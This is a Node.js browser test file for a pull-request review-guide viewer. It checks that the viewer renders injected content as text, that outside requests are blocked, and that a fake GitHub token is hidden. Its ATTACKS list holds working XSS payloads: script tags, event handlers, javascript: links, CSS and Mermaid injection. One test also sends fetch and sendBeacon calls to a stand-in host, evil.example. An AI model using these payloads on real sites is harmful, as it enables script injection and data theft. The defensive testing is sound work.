// A pull request that attacks its reviewer. Every attack gets into the page without being escaped,
// as if Claude had forgotten to.
const assert = require("node:assert");
const { pathToFileURL } = require("node:url");
const { after, afterEach, before, test } = require("node:test");
const { Lab } = require("./lab.cjs");

const EVIL = "https://evil.example";
const SECRET = `ghp_${"a1B2c3".repeat(6)}`;
const ATTACKS = [
  "<script>window.hacked = 'script'</script>",
  `<script src="${EVIL}/a.js"></script>`,
  "<img src=x onerror=\"window.hacked = 'image'\">",
  `<img src="${EVIL}/pixel.png">`,
  "<svg onload=\"window.hacked = 'svg'\"></svg>",
  `<iframe src="${EVIL}"></iframe>`,
  "<iframe srcdoc=\"<script>parent.hacked = 'frame'</script>\"></iframe>",
  `<meta http-equiv="refresh" content="0;url=${EVIL}/refresh">`,
  `<link rel="stylesheet" href="${EVIL}/a.css">`,
  `<style>@import url(${EVIL}/b.css); body { background: url(${EVIL}/c.png) }</style>`,
  `<b style="background: url(${EVIL}/d.png)">bold</b>`,
  '<a id="bad" href="javascript:window.hacked = \'link\'">read more</a>',
  "<!--><script>window.hacked = 'comment'</script>-->",
  "<p title=\"</p><script>window.hacked = 'title'</script>\">",
  "</main></body><script>window.hacked = 'main'</script>",
  `<form action="${EVIL}"><input autofocus onfocus="window.hacked = 'focus'"></form>`,
  "<details open ontoggle=\"window.hacked = 'toggle'\"></details>",
  `<pre class="mermaid">flowchart LR
  A["&lt;img src='${EVIL}/label.png' onerror='window.hacked=1'&gt;"] --> B
  C@{ img: "${EVIL}/node.png", w: 10, h: 10 }
  style A fill:url(${EVIL}/style.png)
  click A "javascript:window.hacked = 'diagram'"</pre>`,
  `const token = "${SECRET}";`,
];

let lab;
before(async () => {
  lab = await Lab.open();
});
afterEach(async () => {
  for (const page of lab.context.pages()) await page.close();
  await lab.stop();
  lab.outside.length = 0;
});
after(() => lab.close());

async function survives(page) {
  await page.locator("#views a[data-view=lesson]").click();
  await page.locator("figure.viz svg").first().waitFor();
  await page.waitForTimeout(1500);
  assert.equal(await page.evaluate(() => window.hacked), undefined);
  assert.deepStrictEqual(lab.outside, []);
  assert.ok(
    await page.getByText("window.hacked = 'script'").count(),
    "the attack is shown as text",
  );
  await page.locator("#views a[data-view=start]").click();
  await page.getByText("shown as text and did not run").waitFor();
  await page.getByText("contains what looks like a secret").waitFor();
  assert.ok(!(await page.content()).includes(SECRET), "the secret is hidden");
}

test("no attack runs or calls home from the list", async () => {
  const page = await lab.page(
    await lab.start(lab.guide("guide-api-1.html", "Attack", ATTACKS.join("\n"))),
  );
  await survives(page);
});

test("no attack runs or calls home from a guide opened from disk", async () => {
  const file = lab.guide("guide-api-1.html", "Attack", ATTACKS.join("\n"));
  assert.match(lab.tool("refresh.py", file), /shown as text[^]*looks like a secret/);
  await survives(await lab.page(pathToFileURL(file).href));
});

test("even a script that gets past the text check is stopped by the browser", async () => {
  const page = await lab.page(await lab.start(lab.guide("guide-api-1.html")));
  await page.evaluate((evil) => {
    const host = document.createElement("div");
    host.innerHTML = `<img src="${evil}/x.png" onerror="window.hacked = 1"><a id="bad" href="javascript:window.hacked = 2">x</a>`;
    document.querySelector("main").prepend(host);
    fetch(evil).catch(() => {});
    navigator.sendBeacon?.(evil, "code");
  }, EVIL);
  await page.locator("#bad").click();
  await page.waitForTimeout(500);
  assert.equal(await page.evaluate(() => window.hacked), undefined);
  assert.deepStrictEqual(lab.outside, []);
});

test("a normal guide needs nothing from outside and shows diagrams and diffs", async () => {
  const file = lab.guide("guide-api-1.html");
  const url = await lab.start(file);
  for (const address of [url, pathToFileURL(file).href]) {
    if (address !== url) lab.tool("refresh.py", file);
    const page = await lab.page(address);
    await page.locator("#views a[data-view=lesson]").click();
    await page.locator("#lesson-1 figure.viz svg").waitFor();
    await page.locator("#views a[data-view=detailed]").click();
    await page.locator(".d2h-wrapper").first().waitFor();
    assert.equal(await page.locator(".guard").count(), 0);
    assert.deepStrictEqual(page.errors, []);
  }
  assert.deepStrictEqual(lab.outside, []);
});

test("another site cannot read or frame a guide", async () => {
  const url = await lab.start(lab.guide("guide-api-1.html"));
  const other = await lab.context.newPage();
  await lab.context.route("http://other.example/", (route) =>
    route.fulfill({ contentType: "text/html", body: "<h1>Other site</h1>" }),
  );
  await other.goto("http://other.example/");
  const read = await other.evaluate(async (address) => {
    const frame = document.createElement("iframe");
    frame.src = address;
    document.body.append(frame);
    const answer = await fetch(address).then(
      (res) => res.text(),
      () => "refused",
    );
    const opaque = await fetch(address, { mode: "no-cors" }).then(
      (res) => res.type,
      () => "refused",
    );
    return { answer, opaque };
  }, url);
  assert.equal(read.answer, "refused");
  assert.notEqual(read.opaque, "basic");
});
